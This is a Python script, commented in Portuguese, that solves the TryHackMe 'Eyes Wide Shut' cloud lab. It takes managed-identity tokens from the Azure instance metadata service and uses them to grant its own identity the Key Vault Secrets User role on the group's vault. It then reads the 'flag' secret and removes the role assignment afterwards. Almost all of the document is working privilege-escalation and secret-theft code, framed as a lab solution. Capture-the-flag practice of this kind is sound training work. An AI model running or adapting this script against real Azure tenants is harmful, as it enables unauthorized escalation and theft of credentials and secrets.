#!/usr/bin/env python3
"""Explora a identidade gerenciada da VM da sala Eyes Wide Shut.

Execute exclusivamente dentro da LinuxVM criada pelo laboratório TryHackMe.
"""

import base64
import json
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid

IMDS = "http://169.254.169.254/metadata"
ARM = "https://management.azure.com"
SECRETS_USER_ROLE = "4633458b-17de-408a-b874-0445c86b69e6"


def get_json(url, headers=None, *, method="GET", data=None):
    request = urllib.request.Request(
        url, headers=headers or {}, method=method, data=data
    )
    with urllib.request.urlopen(request, timeout=20) as response:
        payload = response.read()
        return json.loads(payload) if payload else None


def token_for(resource):
    query = urllib.parse.urlencode(
        {"api-version": "2018-02-01", "resource": resource}
    )
    result = get_json(
        f"{IMDS}/identity/oauth2/token?{query}", {"Metadata": "true"}
    )
    return result["access_token"]


def oid_from_token(token):
    part = token.split(".")[1]
    part += "=" * (-len(part) % 4)
    return json.loads(base64.urlsafe_b64decode(part))["oid"]


def main():
    instance = get_json(
        f"{IMDS}/instance?api-version=2021-02-01", {"Metadata": "true"}
    )["compute"]
    subscription = instance["subscriptionId"]
    resource_group = instance["resourceGroupName"]
    arm_token = token_for(f"{ARM}/")
    principal = oid_from_token(arm_token)
    arm_headers = {"Authorization": f"Bearer {arm_token}"}

    resources = get_json(
        f"{ARM}/subscriptions/{subscription}/resources?api-version=2021-04-01",
        arm_headers,
    )["value"]
    vaults = [
        resource
        for resource in resources
        if resource["type"].lower() == "microsoft.keyvault/vaults"
        and resource["id"].lower()
        .startswith(f"/subscriptions/{subscription}/resourcegroups/{resource_group}/".lower())
    ]
    if len(vaults) != 1:
        raise RuntimeError(f"Esperado um Key Vault neste grupo; encontrados: {len(vaults)}")
    vault = vaults[0]
    vault_name = vault["name"]
    scope = vault["id"]
    print(f"Key Vault identificado: {vault_name}")

    role = (
        f"/subscriptions/{subscription}/providers/Microsoft.Authorization/"
        f"roleDefinitions/{SECRETS_USER_ROLE}"
    )
    assignment_id = uuid.uuid4()
    assignment_url = (
        f"{ARM}{scope}/providers/Microsoft.Authorization/roleAssignments/"
        f"{assignment_id}?api-version=2022-04-01"
    )
    body = json.dumps(
        {"properties": {
            "roleDefinitionId": role,
            "principalId": principal,
            "principalType": "ServicePrincipal",
        }}
    ).encode()

    created = False
    try:
        get_json(
            assignment_url,
            {**arm_headers, "Content-Type": "application/json"},
            method="PUT",
            data=body,
        )
        created = True
        print("Permissão de leitura criada apenas para este Key Vault.")
        vault_headers = {
            "Authorization": f"Bearer {token_for('https://vault.azure.net/')}"
        }
        for attempt in range(1, 31):
            try:
                items = get_json(
                    f"https://{vault_name}.vault.azure.net/secrets?api-version=7.4",
                    vault_headers,
                )["value"]
                for item in items:
                    name = item["id"].split("/secrets/")[1].split("/")[0]
                    if name == "flag":
                        secret = get_json(
                            f"{item['id']}?api-version=7.4", vault_headers
                        )
                        print(f"Segredo {name}: {secret['value']}")
                        return
                raise RuntimeError("O segredo flag não foi encontrado no Key Vault.")
            except urllib.error.HTTPError as error:
                if error.code != 403:
                    raise
                print(f"Permissão em propagação: tentativa {attempt}/30")
                time.sleep(5)
        raise RuntimeError("A permissão não se propagou dentro do limite de tentativas.")
    finally:
        if created:
            get_json(assignment_url, arm_headers, method="DELETE")
            print("Atribuição removida.")


if __name__ == "__main__":
    main()
